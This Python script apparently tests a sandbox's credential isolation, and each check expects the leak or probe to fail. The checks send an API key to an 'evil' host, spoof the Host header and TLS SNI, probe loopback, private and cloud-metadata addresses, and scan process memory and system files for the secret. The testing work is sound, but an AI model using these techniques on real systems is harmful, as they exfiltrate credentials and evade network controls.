# SPDX-License-Identifier: Apache-2.0
import os,re,socket,ssl,urllib.request,subprocess,threading,time
K=os.environ["API_KEY"];A=os.environ["API"];E=os.environ["EVIL"];EP=int(E.split(":")[1])
bad=[]
def say(n,want,f):
    try:r=f()
    except Exception as e:r=f"{type(e).__name__}: {getattr(e,'reason',e)}"
    ok=want in str(r)
    if not ok:bad.append(n)
    print("ok  " if ok else "FAIL",f"{n:44} {str(r)[:110]}",flush=True)
def get(h,hd={},url=None,body=None):
    q=urllib.request.Request(url or f"https://{h}/",headers=hd,data=body)
    try:return urllib.request.urlopen(q,timeout=15).read().decode().strip()
    except urllib.error.HTTPError as e:return f"{e.code} {e.read().decode().strip()}"
def raw(host,port,data=b"",t=4):
    s=socket.create_connection((host,port),t);s.settimeout(t);s.sendall(data);return s.recv(300)
def tls(conn,sni,req):
    c=ssl.create_default_context();c.check_hostname=False
    s=c.wrap_socket(socket.create_connection((conn,EP),5),server_hostname=sni);s.sendall(req);return s.recv(300).decode().split("\r\n\r\n")[-1].strip()
au={"Authorization":"Bearer "+K}
say("interfaces","['lo']",lambda:[n for _,n in socket.if_nameindex()])
say("bound host (echoes the key back)",'you sent Bearer nautra-secret-',lambda:get(A,au))
say("granted host, key in a header",'grants do not let the request go out',lambda:get(E,au))
say("granted host, key in another header",'grants do not let the request go out',lambda:get(E,{"X-Leak":"a"+K+"b"}))
say("granted host, Host: says api.test",'names another host',lambda:get(E,{**au,"Host":A}))
say("granted host, handshake says api.test",'SSL',lambda:tls("evil.test","api.test",b"GET / HTTP/1.1\r\nHost: api.test\r\nConnection: close\r\nAuthorization: Bearer "+K.encode()+b"\r\n\r\n"))
say("bound host over plain http",'grants do not let the request go out',lambda:get("",au,f"http://{A}/"))
say("placeholder in the body to a granted host",'401',lambda:get(E,{},None,K.encode()))
say("the host's loopback service, by address",'ConnectionRefusedError',lambda:raw("127.0.0.1",int(os.environ["OTHER"])))
for a in ("10.0.2.2","192.168.1.1","169.254.169.254","1.1.1.1","8.8.8.8"):say(f"address {a}:443",'unreachable',lambda:raw(a,443))
say("a port no grant names",'ConnectionRefusedError',lambda:raw("api.test",22))
say("name that was not granted",'grants do not let the request go out',lambda:get("other.test"))
def many():
    ok=[];t=time.time()
    th=[threading.Thread(target=lambda:ok.append(get(A,au)[:3])) for _ in range(20)]
    [x.start() for x in th];[x.join() for x in th];return f"{ok.count('200')} of 20 ok in {time.time()-t:.1f} s"
say("20 requests at once",'20 of 20',many)
pat=re.compile(b"z"+b"q[0-9a-f]{32}");seen=set();read=0;procs=[]
for p in filter(str.isdigit,os.listdir("/proc")):
    try:
        name=open(f"/proc/{p}/comm").read().strip();m=open(f"/proc/{p}/mem","rb",0);got=0
        for l in open(f"/proc/{p}/maps"):
            a,b=[int(x,16) for x in l.split()[0].split("-")]
            if l.split()[1][0]=="r":
                while a<b:
                    n=min(b-a,1<<20)
                    try:m.seek(a);d=m.read(n)
                    except Exception:d=b""
                    got+=len(d);seen|=set(pat.findall(d));a+=n
                    if got>120<<20:break
            if got>120<<20:break
        if got:read+=got;procs.append(f"{name}:{got>>20}M")
    except Exception:pass
say("mount, read-only","Read-only",lambda:open("/in/new","w"))
say("mount, what it holds","from the host",lambda:open("/in/note").read())
say("standard input","typed",lambda:__import__("sys").stdin.read())
say("real key in memory","set() in",lambda:f"{seen} in {read>>20} MiB of {len(procs)} processes")
f=set();n=0
for r in ("/etc","/tmp","/root","/var","/run","/dev/shm"):
    for d,_,fs in os.walk(r):
        for x in fs:
            try:b=open(os.path.join(d,x),"rb").read(4<<20);n+=1;f|=set(pat.findall(b))
            except Exception:pass
say("real key in files","set() in",lambda:f"{f} in {n} files")
raise SystemExit(len(bad))
